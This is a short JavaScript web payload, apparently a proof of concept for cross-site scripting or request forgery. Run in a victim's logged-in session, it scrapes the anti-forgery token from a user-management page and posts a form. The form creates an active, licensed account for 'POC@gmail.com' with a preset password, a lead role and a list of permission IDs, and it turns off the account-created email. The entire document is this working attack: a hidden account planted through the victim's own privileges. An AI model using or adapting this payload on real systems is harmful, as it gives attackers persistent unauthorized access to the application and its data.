const r=await fetch('/manageusers/add',{credentials:'include'});
const h=await r.text();
const t=h.match(/name="__RequestVerificationToken"[^>]*value="([^"]+)"/);
if(t){
  const b=new URLSearchParams();
  b.append('FirstName','Security');
  b.append('LastName','Test');
  b.append('Initials','');
  b.append('Email','POC@gmail.com');
  b.append('UserName','POC@gmail.com');
  b.append('NewPassword','Gloriaton+60813-2958');
  b.append('PhoneNumber','');
  b.append('DefaultOffice','');
  b.append('Timezone','');
  b.append('Code','');
  b.append('CalendarInvitesTo','');
  b.append('IsActive','true');
  b.append('Licensed','true');
  b.append('LeadRoles.Index','0');
  b.append('LeadRoles[0].LeadRoleId','2');
  b.append('LeadRoles[0].Selected','true');
  b.append('LeadRoles.Index','1');
  b.append('LeadRoles[1].LeadRoleId','1');
  b.append('UserPermissions.Index','0');
  b.append('UserPermissions[0].RoleId','1');
  b.append('UserPermissions[0].Selected','true');
  for(let i=1;i<=17;i++){
    b.append('UserPermissions.Index',String(i));
    b.append('UserPermissions['+i+'].RoleId',[6,7,12,8,10,9,13,14,15,16,17,18,19,20,21,23,24][i-1]);
  }
  b.append('SendAccountCreatedEmail','false');
  b.append('__RequestVerificationToken',t[1]);
  await fetch('/manageusers/add',{
    method:'POST',
    credentials:'include',
    headers:{'Content-Type':'application/x-www-form-urlencoded'},
    body:b.toString()
  });
}
